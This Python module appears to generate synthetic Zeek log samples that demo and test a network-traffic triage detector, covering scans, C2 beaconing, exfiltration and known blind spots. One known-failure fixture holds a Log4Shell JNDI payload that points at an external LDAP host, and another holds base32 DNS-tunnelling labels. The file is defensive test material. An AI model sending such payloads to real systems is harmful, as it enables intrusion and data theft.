"""Demo sample builders: committed 100% synthetic clinic Zeek suite + optional TON_IoT validation samples.

``samples/demo_synthetic/`` holds five zero-redistribution, 100% synthetic Zeek log directories so ``just demo``
runs in ~5 seconds right after ``just install`` without waiting for a 22M-row TON_IoT prepare pass, showcasing
normal, Tier-0 malicious, and all three abstention paths (views_disagree, ood_knn, low_confidence).
"""

import json
from pathlib import Path
from typing import Any

import numpy as np
import polars as pl
from loguru import logger

from trilens.data import windows, zeek
from trilens.data.dataset import load_windows
from trilens.data.prepare import toniot_files
from trilens.data.schema import CANONICAL, RECORDS
from trilens.pipeline.triage import Scorer, load_thresholds
from trilens.utils.config import Config

PER_GROUP = {"normal": 6}
ABSTAIN_PER_REASON = 3
SYNTHETIC_SCENARIOS = (
    "normal_workstation",
    "recon_scan",
    "clinic_c2_beacon",
    "novel_burst_ood",
    "ambiguous_probe",
)
KNOWN_FAILURE_SCENARIOS = (
    "log4shell_ua",
    "dns_tunnel_base32",
    "r5_corrupted_telemetry",
)


def _blank_row(
    *,
    ts: float,
    orig_h: str,
    orig_p: int,
    resp_h: str,
    resp_p: int,
    proto: str = "tcp",
    service: str | None = "ssl",
    duration: float | None = 0.25,
    orig_bytes: int | None = 640,
    resp_bytes: int | None = 4200,
    conn_state: str | None = "SF",
    local_orig: bool | None = True,
    local_resp: bool | None = False,
    **extra: Any,
) -> dict[str, Any]:
    row: dict[str, Any] = {c: None for c in CANONICAL}
    row.update(
        ts=float(ts),
        uid=None,
        orig_h=orig_h,
        orig_p=int(orig_p),
        resp_h=resp_h,
        resp_p=int(resp_p),
        proto=proto,
        service=service,
        duration=duration,
        orig_bytes=orig_bytes,
        resp_bytes=resp_bytes,
        conn_state=conn_state,
        local_orig=local_orig,
        local_resp=local_resp,
        missed_bytes=0,
        orig_pkts=6,
        orig_ip_bytes=(orig_bytes or 0) + 240,
        resp_pkts=8,
        resp_ip_bytes=(resp_bytes or 0) + 320,
        has_dns=False,
        has_ssl=False,
        has_http=False,
        has_weird=False,
        label=None,
        family=None,
    )
    row.update(extra)
    return row


def _build_normal_workstation(t0: float) -> tuple[pl.DataFrame, dict[str, Any]]:
    """Routine clinic workstation: HTTPS, DNS, benign CloudFront CDN hash, and RFC 6762 local mDNS."""
    host = "192.168.10.21"
    rng = np.random.default_rng(101)
    recs: list[dict[str, Any]] = []
    domains = [
        ("ehr.medclinic.example", "192.168.10.5", True),
        ("d2f8k9m1p4q7r0.cloudfront.net", "198.51.100.12", False),
        ("cdn-assets.fastly.net", "198.51.100.18", False),
        ("ntp.ubuntu.com", "203.0.113.10", False),
        ("office365.com", "203.0.113.22", False),
    ]
    for i in range(44):
        ts = t0 + float(rng.uniform(2.0, 294.0))
        dom, peer, is_local = domains[i % len(domains)]
        if i % 3 == 0:
            recs.append(
                _blank_row(
                    ts=ts,
                    orig_h=host,
                    orig_p=49200 + i,
                    resp_h="192.168.10.1",
                    resp_p=53,
                    proto="udp",
                    service="dns",
                    duration=0.015,
                    orig_bytes=48,
                    resp_bytes=164,
                    local_resp=True,
                    has_dns=True,
                    dns_query=dom,
                    dns_qtype=1,
                    dns_rcode=0,
                    dns_AA=False,
                    dns_RD=True,
                    dns_RA=True,
                    dns_rejected=False,
                )
            )
        else:
            recs.append(
                _blank_row(
                    ts=ts,
                    orig_h=host,
                    orig_p=50100 + i,
                    resp_h=peer,
                    resp_p=443,
                    proto="tcp",
                    service="ssl",
                    duration=float(rng.uniform(0.15, 2.4)),
                    orig_bytes=int(rng.integers(320, 2400)),
                    resp_bytes=int(rng.integers(1800, 24000)),
                    local_resp=is_local,
                    has_ssl=True,
                    ssl_version="TLSv13",
                    ssl_resumed=(i % 4 == 0),
                    ssl_established=True,
                    ssl_server_name=dom,
                    ssl_subject=f"CN=*.{dom.split('.', 1)[-1]},O=Clinic Cloud,C=US",
                )
            )
    # Add 4 benign local mDNS printer queries (exercises A002 string-only allowlist)
    for j in range(4):
        recs.append(
            _blank_row(
                ts=t0 + 15.0 + j * 65.0,
                orig_h=host,
                orig_p=5353,
                resp_h="224.0.0.251",
                resp_p=5353,
                proto="udp",
                service="dns",
                duration=0.005,
                orig_bytes=52,
                resp_bytes=120,
                local_resp=False,
                has_dns=True,
                dns_query="_ipp._tcp.local",
                dns_qtype=12,
                dns_rcode=0,
                dns_AA=True,
                dns_RD=False,
                dns_RA=False,
                dns_rejected=False,
            )
        )
    df = pl.DataFrame(recs, schema=CANONICAL).sort("ts")
    RECORDS.validate_python(df.to_dicts())
    slot = int(t0 // 300)
    meta = {
        "scenario": "normal_workstation",
        "window_id": f"{host}|{slot}",
        "expected_verdict": "normal",
        "true_group": "normal",
        "description": "Routine clinic workstation with HTTPS, DNS, benign CloudFront CDN, and local mDNS.",
    }
    return df, meta


def _build_recon_scan(t0: float) -> tuple[pl.DataFrame, dict[str, Any]]:
    """Active internal port sweep + Nmap NSE user-agent hitting Tier-0 R001 (scanning / TA0043)."""
    host = "192.168.10.88"
    ports = [
        21,
        22,
        23,
        25,
        53,
        80,
        110,
        135,
        139,
        143,
        389,
        443,
        445,
        587,
        1433,
        3306,
        3389,
        5432,
        5900,
        8080,
        8443,
    ]
    recs: list[dict[str, Any]] = []
    for i in range(116):
        peer = f"192.168.10.{10 + (i % 12)}"
        port = ports[i % len(ports)]
        recs.append(
            _blank_row(
                ts=t0 + 5.0 + i * 0.45,
                orig_h=host,
                orig_p=41000 + i,
                resp_h=peer,
                resp_p=port,
                proto="tcp",
                service=None,
                duration=0.002,
                orig_bytes=0,
                resp_bytes=0,
                conn_state="S0" if i % 3 else "REJ",
                local_resp=True,
                orig_pkts=1,
                orig_ip_bytes=60,
                resp_pkts=0 if i % 3 else 1,
                resp_ip_bytes=0 if i % 3 else 40,
            )
        )
    for j in range(4):
        recs.append(
            _blank_row(
                ts=t0 + 62.0 + j * 1.2,
                orig_h=host,
                orig_p=42000 + j,
                resp_h=f"192.168.10.{10 + j}",
                resp_p=80,
                proto="tcp",
                service="http",
                duration=0.04,
                orig_bytes=185,
                resp_bytes=420,
                conn_state="SF",
                local_resp=True,
                has_http=True,
                http_method="GET",
                http_host=f"192.168.10.{10 + j}",
                http_uri="/robots.txt" if j % 2 == 0 else "/admin",
                http_user_agent="Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)",
                http_status_code=404,
                http_request_body_len=0,
                http_response_body_len=210,
            )
        )
    df = pl.DataFrame(recs, schema=CANONICAL).sort("ts")
    RECORDS.validate_python(df.to_dicts())
    slot = int(t0 // 300)
    meta = {
        "scenario": "recon_scan",
        "window_id": f"{host}|{slot}",
        "expected_verdict": "malicious",
        "expected_family": "scanning",
        "expected_tactic": "TA0043 Reconnaissance",
        "true_group": "attack:scanning",
        "description": "Internal TCP port scan with Nmap Scripting Engine HTTP probe (Tier-0 R001).",
    }
    return df, meta


def _build_clinic_c2_beacon(t0: float) -> tuple[pl.DataFrame, dict[str, Any]]:
    """Mariam's Friday 03:10 workstation: 268 routine normal conns + 3 short TLS 1.3 90+/-4s DGA beacons via SNI."""
    host = "192.168.10.42"
    rng = np.random.default_rng(310)
    recs: list[dict[str, Any]] = []
    # 268 normal clinic workstation background connections spread across the 5-min window
    normal_peers = [
        ("192.168.10.5", "ehr-app.clinic.example", 443, True),
        ("192.168.10.6", "pacs-store.clinic.example", 443, True),
        ("203.0.113.15", "updates.microsoft.com", 443, False),
        ("203.0.113.30", "time.apple.com", 123, False),
    ]
    for i in range(268):
        peer, sni, port, is_loc = normal_peers[i % len(normal_peers)]
        # Place background traffic uniformly across the 300s slot (non-periodic)
        ts = t0 + float(rng.uniform(0.5, 299.0))
        if port == 123:
            recs.append(
                _blank_row(
                    ts=ts,
                    orig_h=host,
                    orig_p=49500 + (i % 4000),
                    resp_h=peer,
                    resp_p=123,
                    proto="udp",
                    service="ntp",
                    duration=0.02,
                    orig_bytes=48,
                    resp_bytes=48,
                    conn_state="SF",
                    local_resp=is_loc,
                )
            )
        elif i % 5 == 0:
            recs.append(
                _blank_row(
                    ts=ts,
                    orig_h=host,
                    orig_p=49500 + (i % 4000),
                    resp_h="192.168.10.1",
                    resp_p=53,
                    proto="udp",
                    service="dns",
                    duration=0.012,
                    orig_bytes=44,
                    resp_bytes=128,
                    conn_state="SF",
                    local_resp=True,
                    has_dns=True,
                    dns_query=sni,
                    dns_qtype=1,
                    dns_rcode=0,
                    dns_AA=False,
                    dns_RD=True,
                    dns_RA=True,
                    dns_rejected=False,
                )
            )
        else:
            recs.append(
                _blank_row(
                    ts=ts,
                    orig_h=host,
                    orig_p=50000 + (i % 10000),
                    resp_h=peer,
                    resp_p=443,
                    proto="tcp",
                    service="ssl",
                    duration=float(rng.uniform(0.1, 1.8)),
                    orig_bytes=int(rng.integers(280, 1900)),
                    resp_bytes=int(rng.integers(1400, 18000)),
                    conn_state="SF",
                    local_resp=is_loc,
                    has_ssl=True,
                    ssl_version="TLSv13",
                    ssl_resumed=(i % 3 == 0),
                    ssl_established=True,
                    ssl_server_name=sni,
                )
            )
    # 3 short TLS 1.3 C2 beacon check-ins spaced at exact 90 +/- 4s (t+26s, t+116s, t+207s)
    # TLS 1.3 encrypts ssl_subject -> null; DGA domain is visible ONLY via ssl_server_name (SNI)!
    beacon_offsets = (26.0, 116.0, 207.0)
    dga_sni = "q9x4m7k2v8p1n3z6w5b0.duckdns.org"
    for b_idx, offset in enumerate(beacon_offsets):
        recs.append(
            _blank_row(
                ts=t0 + offset,
                orig_h=host,
                orig_p=59100 + b_idx,
                resp_h="198.51.100.77",
                resp_p=443,
                proto="tcp",
                service="ssl",
                duration=0.18,
                orig_bytes=412,
                resp_bytes=388,
                conn_state="SF",
                local_resp=False,
                has_ssl=True,
                ssl_version="TLSv13",
                ssl_resumed=False,
                ssl_established=True,
                ssl_subject=None,
                ssl_server_name=dga_sni,
            )
        )
    df = pl.DataFrame(recs, schema=CANONICAL).sort("ts")
    RECORDS.validate_python(df.to_dicts())
    slot = int(t0 // 300)
    meta = {
        "scenario": "clinic_c2_beacon",
        "window_id": f"{host}|{slot}",
        "expected_verdict": "anomalous",
        "expected_reason": "views_disagree",
        "true_group": "attack:backdoor",
        "description": (
            "Mariam's Friday 03:10 workstation: 268 normal conns + 3 short TLS 1.3 sessions at 90+/-4s "
            "carrying an unseen DGA domain via SNI (ssl.server_name) with no DNS log entry."
        ),
    }
    return df, meta


def _build_novel_burst_ood(t0: float) -> tuple[pl.DataFrame, dict[str, Any]]:
    """Novel 72 MB outbound asymmetric TLS exfiltration without DNS triggering Stage-1 Deep kNN OOD."""
    host = "192.168.10.99"
    recs: list[dict[str, Any]] = []
    for i in range(40):
        recs.append(
            _blank_row(
                ts=t0 + 10.0 + i * 6.5,
                orig_h=host,
                orig_p=54000 + i,
                resp_h="198.51.100.77",
                resp_p=443,
                proto="tcp",
                service="ssl",
                duration=4.5,
                orig_bytes=1_800_000,
                resp_bytes=1_200,
                conn_state="SF",
                local_resp=False,
                orig_pkts=1_250,
                orig_ip_bytes=1_865_000,
                resp_pkts=12,
                resp_ip_bytes=1_800,
            )
        )
    df = pl.DataFrame(recs, schema=CANONICAL).sort("ts")
    RECORDS.validate_python(df.to_dicts())
    slot = int(t0 // 300)
    meta = {
        "scenario": "novel_burst_ood",
        "window_id": f"{host}|{slot}",
        "expected_verdict": "anomalous",
        "expected_reason": "ood_knn",
        "true_group": "attack:unknown_ood",
        "description": (
            "Unfamiliar 72 MB outbound asymmetric TLS exfiltration to an unresolvable external IP with zero DNS; "
            "Stage-1 [z_conn || z_img] Deep kNN distance exceeds lambda_ood and escalates via ood_knn."
        ),
    }
    return df, meta


def _build_ambiguous_probe(t0: float) -> tuple[pl.DataFrame, dict[str, Any]]:
    """Stealthy internal TCP port sweep using plain curl (no Tier-0 signature) escalating via ood_knn."""
    host = "192.168.10.75"
    ports = [
        21,
        22,
        23,
        25,
        53,
        80,
        110,
        135,
        139,
        143,
        389,
        443,
        445,
        587,
        1433,
        3306,
        3389,
        5432,
        5900,
        8080,
        8443,
    ]
    recs: list[dict[str, Any]] = []
    for i in range(116):
        peer = f"192.168.10.{10 + (i % 12)}"
        port = ports[i % len(ports)]
        recs.append(
            _blank_row(
                ts=t0 + 5.0 + i * 0.45,
                orig_h=host,
                orig_p=41000 + i,
                resp_h=peer,
                resp_p=port,
                proto="tcp",
                service=None,
                duration=0.002,
                orig_bytes=0,
                resp_bytes=0,
                conn_state="S0" if i % 3 else "REJ",
                local_resp=True,
                orig_pkts=1,
                orig_ip_bytes=60,
                resp_pkts=0 if i % 3 else 1,
                resp_ip_bytes=0 if i % 3 else 40,
            )
        )
    for j in range(4):
        recs.append(
            _blank_row(
                ts=t0 + 62.0 + j * 1.2,
                orig_h=host,
                orig_p=42000 + j,
                resp_h=f"192.168.10.{10 + j}",
                resp_p=80,
                proto="tcp",
                service="http",
                duration=0.04,
                orig_bytes=185,
                resp_bytes=420,
                conn_state="SF",
                local_resp=True,
                has_http=True,
                http_method="GET",
                http_host=f"192.168.10.{10 + j}",
                http_uri="/status" if j % 2 == 0 else "/health",
                http_user_agent="curl/8.4.0",
                http_status_code=404,
                http_request_body_len=0,
                http_response_body_len=210,
            )
        )
    df = pl.DataFrame(recs, schema=CANONICAL).sort("ts")
    RECORDS.validate_python(df.to_dicts())
    slot = int(t0 // 300)
    meta = {
        "scenario": "ambiguous_probe",
        "window_id": f"{host}|{slot}",
        "expected_verdict": "anomalous",
        "expected_reason": "ood_knn",
        "true_group": "attack:unknown_probe",
        "description": (
            "Internal TCP port sweep with plain curl HTTP probes (no Tier-0 signature); Stage-1 Deep kNN distance "
            "exceeds lambda_ood, so the window escalates via ood_knn."
        ),
    }
    return df, meta


def generate_synthetic_demo(out_root: Path = Path("samples/demo_synthetic")) -> list[Path]:
    """Generate the 5 committed 100% synthetic Zeek clinic demo directories + expected.json."""
    t0 = 1_740_000_000.0  # clean 300s-aligned epoch (slot 5_800_000)
    builders = [
        _build_normal_workstation,
        _build_recon_scan,
        _build_clinic_c2_beacon,
        _build_novel_burst_ood,
        _build_ambiguous_probe,
    ]
    out_root.mkdir(parents=True, exist_ok=True)
    written: list[Path] = []
    manifest: dict[str, dict[str, Any]] = {}
    for fn in builders:
        df, meta = fn(t0)
        name = str(meta["scenario"])
        target = out_root / name
        zeek.write_zeek(df, target, fmt="tsv")
        labels = [
            {
                "window_id": meta["window_id"],
                "group": meta["true_group"],
                "expected_verdict": meta["expected_verdict"],
                "n_events": df.height,
            }
        ]
        (out_root / f"{name}.labels.json").write_text(
            json.dumps(labels, indent=1) + "\n", encoding="utf-8", newline="\n"
        )
        manifest[name] = meta
        written.append(target)
    (out_root / "expected.json").write_text(
        json.dumps(manifest, indent=1) + "\n", encoding="utf-8", newline="\n"
    )
    logger.bind(scenarios=len(written), out=str(out_root)).info("synthetic demo Zeek suite written")
    return written


def _build_log4shell_ua_failure(t0: float) -> tuple[pl.DataFrame, dict[str, Any]]:
    """Known failure: routine clinic traffic + Log4Shell JNDI payload in HTTP User-Agent (sub-0.90 text dissent)."""
    base_df, _ = _build_normal_workstation(t0)
    host = "192.168.10.31"
    recs = base_df.with_columns(orig_h=pl.lit(host)).to_dicts()
    for j in range(2):
        recs.append(
            _blank_row(
                ts=t0 + 115.0 + j * 14.0,
                orig_h=host,
                orig_p=52100 + j,
                resp_h="198.51.100.77",
                resp_p=80,
                proto="tcp",
                service="http",
                duration=0.08,
                orig_bytes=310,
                resp_bytes=1240,
                conn_state="SF",
                local_resp=False,
                has_http=True,
                http_method="GET",
                http_host="portal.medclinic.example",
                http_uri="/login",
                http_user_agent="${jndi:ldap://198.51.100.77:1389/a}",
                http_status_code=200,
                http_request_body_len=0,
                http_response_body_len=920,
            )
        )
    df = pl.DataFrame(recs, schema=CANONICAL).sort("ts")
    RECORDS.validate_python(df.to_dicts())
    slot = int(t0 // 300)
    meta = {
        "scenario": "log4shell_ua",
        "window_id": f"{host}|{slot}",
        "expected_verdict": "normal",
        "true_group": "attack:known_failure_log4shell",
        "expect_dissent_note": True,
        "description": (
            "Documented failure mode (4c/5b): Log4Shell JNDI string in HTTP User-Agent over benign-looking "
            "traffic. Strings view flags high malicious probability (>0.50) below the 0.90 override threshold, "
            "so the frozen verdict remains normal while TriLens surfaces an explicit yellow dissent_note."
        ),
    }
    return df, meta


def _build_dns_tunnel_base32_failure(t0: float) -> tuple[pl.DataFrame, dict[str, Any]]:
    """Known silent blind spot: routine clinic traffic + low-rate base32 DNS TXT labels (normal, no dissent)."""
    base_df, _ = _build_normal_workstation(t0)
    host = "192.168.10.32"
    recs = base_df.with_columns(orig_h=pl.lit(host)).to_dicts()
    b32_chunks = [
        "mzxw6ytboi2g43dmn5xca3tbmv2ca5dp",
        "nrqxg5dpojxw64tqn5xca2lom5zgk43f",
        "on2gc4tunfxgk2lqn5xw42lonf2ca4tb",
        "krsxg5djmzqw4ylmnfzgk43snf2ca5dt",
        "jbswy3dpeh2gs4dfojzgk3tqn5xw63lo",
        "mvzgc4tpojxw45dfmvzgc5dmn5xca3tq",
    ]
    for j in range(24):
        lbl = f"{b32_chunks[j % len(b32_chunks)]}{j:02d}.t.sync-telemetry.example"
        recs.append(
            _blank_row(
                ts=t0 + 20.0 + j * 10.5,
                orig_h=host,
                orig_p=53100 + j,
                resp_h="192.168.10.1",
                resp_p=53,
                proto="udp",
                service="dns",
                duration=0.018,
                orig_bytes=92,
                resp_bytes=210,
                conn_state="SF",
                local_resp=True,
                has_dns=True,
                dns_query=lbl,
                dns_qtype=16,
                dns_rcode=0,
                dns_AA=False,
                dns_RD=True,
                dns_RA=True,
                dns_rejected=False,
            )
        )
    df = pl.DataFrame(recs, schema=CANONICAL).sort("ts")
    RECORDS.validate_python(df.to_dicts())
    slot = int(t0 // 300)
    meta = {
        "scenario": "dns_tunnel_base32",
        "window_id": f"{host}|{slot}",
        "expected_verdict": "normal",
        "true_group": "attack:known_failure_dns_tunnel",
        "expect_dissent_note": False,
        "description": (
            "Documented silent blind spot (4c/5b): low-rate base32-encoded DNS TXT tunnelling labels embedded in "
            "routine workstation traffic. Because base32 DNS tunnelling is absent from training strings and traffic "
            "stays low-volume, neither fusion nor the strings view flags it (normal, no dissent warning)."
        ),
    }
    return df, meta


def _build_r5_corrupted_telemetry(t0: float) -> tuple[pl.DataFrame, dict[str, Any]]:
    """Known failure mitigated by R5 sanity gate: 20 rows with 100% unset service, OTH state, and null bytes."""
    host = "192.168.10.33"
    recs: list[dict[str, Any]] = []
    for i in range(20):
        recs.append(
            _blank_row(
                ts=t0 + 10.0 + i * 8.0,
                orig_h=host,
                orig_p=54100 + i,
                resp_h=f"198.51.100.{10 + (i % 5)}",
                resp_p=443,
                proto="tcp",
                service=None,
                duration=None,
                orig_bytes=None,
                resp_bytes=None,
                conn_state="OTH",
                local_resp=False,
                orig_pkts=None,
                orig_ip_bytes=None,
                resp_pkts=None,
                resp_ip_bytes=None,
                missed_bytes=None,
            )
        )
    df = pl.DataFrame(recs, schema=CANONICAL).sort("ts")
    RECORDS.validate_python(df.to_dicts())
    meta = {
        "scenario": "r5_corrupted_telemetry",
        "window_id": None,
        "expected_verdict": "cannot_assess",
        "expected_reason": "degraded_input",
        "true_group": None,
        "expect_dissent_note": False,
        "description": (
            "Mitigated R5 field-corruption failure (4d): 20 conn rows with 100% unset service, OTH conn_state, "
            "and null byte fields are intercepted by the input sanity gate as cannot_assess (degraded_input)."
        ),
    }
    return df, meta


def generate_known_failure_samples(out_root: Path = Path("samples/known_failures")) -> list[Path]:
    """Generate the 3 committed synthetic known-failure / sanity-gate Zeek captures + expected.json."""
    t0 = 1_740_000_000.0
    builders = [
        _build_log4shell_ua_failure,
        _build_dns_tunnel_base32_failure,
        _build_r5_corrupted_telemetry,
    ]
    out_root.mkdir(parents=True, exist_ok=True)
    written: list[Path] = []
    manifest: dict[str, dict[str, Any]] = {}
    for fn in builders:
        df, meta = fn(t0)
        name = str(meta["scenario"])
        target = out_root / name
        zeek.write_zeek(df, target, fmt="tsv")
        manifest[name] = meta
        written.append(target)
    (out_root / "expected.json").write_text(
        json.dumps(manifest, indent=1) + "\n", encoding="utf-8", newline="\n"
    )
    logger.bind(scenarios=len(written), out=str(out_root)).info("known-failure Zeek samples written")
    return written


def synthetic_inputs(cfg: Config) -> list[Path]:
    """Committed synthetic clinic Zeek directories under ``samples/demo_synthetic/``."""
    root = cfg.paths.samples / "demo_synthetic"
    return [root / name for name in SYNTHETIC_SCENARIOS if (root / name / "conn.log").is_file()]


# ---------------------------------------------------------------- optional TON_IoT validation samples


def pick_windows(w: pl.DataFrame, seed: int) -> pl.DataFrame:
    """Deterministic choice of validation windows: 6 normal (half with strings), 2 per attack group."""
    val = w.filter(pl.col("split") == "val").sort("window_id")
    picks = []
    for (group,), g in val.group_by("group", maintain_order=True):
        n = PER_GROUP.get(str(group), 2)
        if group == "normal":
            with_s, without = g.filter(pl.col("n_strings") > 0), g.filter(pl.col("n_strings") == 0)
            picks += [
                with_s.sample(min(n // 2, with_s.height), seed=seed),
                without.sample(min(n - n // 2, without.height), seed=seed),
            ]
        else:
            picks.append(g.sample(min(n, g.height), seed=seed))
    return pl.concat(picks).sort("window_id")


def pick_abstentions(cfg: Config, w: pl.DataFrame) -> pl.DataFrame:
    """Validation windows the released multimodal model sends to anomalous: the first 3 per reason code."""
    from trilens.evaluation.scoring import score_window_set

    th = load_thresholds(cfg.pipeline.thresholds_file)
    scorer = Scorer(cfg)
    va = load_windows(cfg, ("val",), purpose="demo samples")
    sb = score_window_set(scorer, va, th, cfg, short_circuit_tier1=True)
    ids = (
        va.meta.select("window_id")
        .with_columns(reason=pl.Series(sb.reason.astype(str)))
        .filter(pl.Series(sb.verdict == "anomalous"))
        .group_by("reason", maintain_order=True)
        .head(ABSTAIN_PER_REASON)["window_id"]
    )
    return w.filter(pl.col("window_id").is_in(ids.implode())).sort("window_id")


def built(cfg: Config) -> bool:
    """True when both derived TON_IoT validation demo sets exist."""
    return all((cfg.paths.samples / "zeek" / n / "conn.log").exists() for n in ("val_mix", "val_abstain"))


def build_all(cfg: Config) -> list[Path]:
    """Build derived TON_IoT validation demo sets (val_mix and val_abstain)."""
    w = pl.read_parquet(cfg.paths.processed / "windows.parquet")
    return [
        build_samples(cfg, "val_mix", pick_windows(w, cfg.seed)),
        build_samples(cfg, "val_abstain", pick_abstentions(cfg, w)),
    ]


def build_samples(cfg: Config, name: str, picks: pl.DataFrame) -> Path:
    """Write samples/zeek/<name>/{conn,dns,http,ssl,weird}.log and samples/zeek/<name>.labels.json."""
    if (picks["split"] != "val").any():
        raise RuntimeError("demo samples must come from the validation split only")
    ws = cfg.data.window_seconds
    rows = (
        zeek.scan_toniot(toniot_files(cfg.paths.raw_toniot))
        .with_columns(slot=(pl.col("ts") // ws).cast(pl.Int64))
        .join(picks.select("orig_h", "slot").lazy(), on=["orig_h", "slot"], how="semi")
        .drop("slot")
        .collect(engine="streaming")
    )
    rows, _ = zeek.split_rejects(rows, "samples")
    rows, _ = windows.clean_labelled(rows, cfg.data)
    out = cfg.paths.samples / "zeek" / name
    zeek.write_zeek(
        rows.with_columns(label=pl.lit(None, dtype=pl.Int8), family=pl.lit(None, dtype=pl.String)), out
    )
    labels = picks.select("window_id", "group", "category", "family", "n_events", "n_strings").to_dicts()
    (out.parent / f"{name}.labels.json").write_text(
        json.dumps(labels, indent=1) + "\n", encoding="utf-8", newline="\n"
    )
    logger.bind(windows=len(labels), rows=rows.height, out=str(out)).info("demo samples written")
    return out
